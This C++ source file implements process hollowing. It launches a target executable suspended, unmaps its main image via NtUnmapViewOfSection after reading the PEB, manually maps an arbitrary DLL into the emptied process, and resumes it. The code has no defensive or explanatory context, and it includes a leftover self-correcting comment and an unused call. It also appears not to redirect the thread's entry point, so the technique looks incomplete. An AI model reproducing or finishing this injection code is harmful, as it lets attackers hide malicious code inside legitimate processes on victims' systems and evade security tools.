#include "process_hollower.h"
#include "manual_mapper.h"
#include <tlhelp32.h>
#include "nt_types.h"
#include <iostream>

// Extern declaration
extern pNtQueryInformationProcess NtQueryInformationProcess;

bool ProcessHollower::HollowProcess(const std::string& targetExe, const std::string& dllPath) {
    std::cout << "Starting process hollowing for " << targetExe << std::endl;
    
    PROCESS_INFORMATION pi;
    if (!CreateSuspendedProcess(targetExe, pi)) {
        std::cout << "Failed to create suspended process" << std::endl;
        return false;
    }
    std::cout << "Process created suspended" << std::endl;

    if (!UnmapProcessMemory(pi.hProcess)) {
        std::cout << "Failed to unmap process memory" << std::endl;
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return false;
    }
    std::cout << "Process memory unmapped" << std::endl;

    if (!MapDLLIntoProcess(pi.hProcess, dllPath)) {
        std::cout << "Failed to map DLL into process" << std::endl;
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return false;
    }
    std::cout << "DLL mapped into process" << std::endl;

    if (!ResumeProcess(pi)) {
        std::cout << "Failed to resume process" << std::endl;
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return false;
    }
    std::cout << "Process resumed" << std::endl;

    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return true;
}

bool ProcessHollower::CreateSuspendedProcess(const std::string& exePath, PROCESS_INFORMATION& pi) {
    STARTUPINFOA si = { sizeof(si) };

    if (!CreateProcessA(exePath.c_str(), NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        return false;
    }

    return true;
}

bool ProcessHollower::UnmapProcessMemory(HANDLE process) {
    // Get PEB to find base address
    PROCESS_BASIC_INFORMATION pbi;
    ULONG returnLength;

    if (NtQueryInformationProcess(process, ProcessBasicInformation, &pbi, sizeof(pbi), &returnLength) != 0) {
        return false;
    }

    PEB peb;
    if (!ReadProcessMemory(process, pbi.PebBaseAddress, &peb, sizeof(peb), NULL)) {
        return false;
    }

    // Unmap the main module - ImageBaseAddress is Reserved3[1]
    HMODULE baseModule = (HMODULE)peb.Reserved3[1];
    std::cout << "Unmapping base module at 0x" << std::hex << (ULONGLONG)baseModule << std::endl;
    
    NTSTATUS status = NtUnmapViewOfSection(process, baseModule);
    if (status != 0) {
        std::cout << "NtUnmapViewOfSection failed with status 0x" << std::hex << status << std::endl;
        return false;
    }

    return true;
}

bool ProcessHollower::MapDLLIntoProcess(HANDLE process, const std::string& dllPath) {
    // Use manual mapper to map into the hollowed process
    DWORD pid;
    GetProcessId(process); // Wait, this is wrong. We need the PID, but we have the handle.

    // Actually, since we have the handle, we can pass it directly to ManualMapper
    // But ManualMapper expects PID. Let's modify it to accept HANDLE too.

    // For now, get PID from handle
    pid = GetProcessId(process);
    return ManualMapper::MapDLL(pid, dllPath);
}

bool ProcessHollower::ResumeProcess(PROCESS_INFORMATION& pi) {
    return ResumeThread(pi.hThread) != (DWORD)-1;
}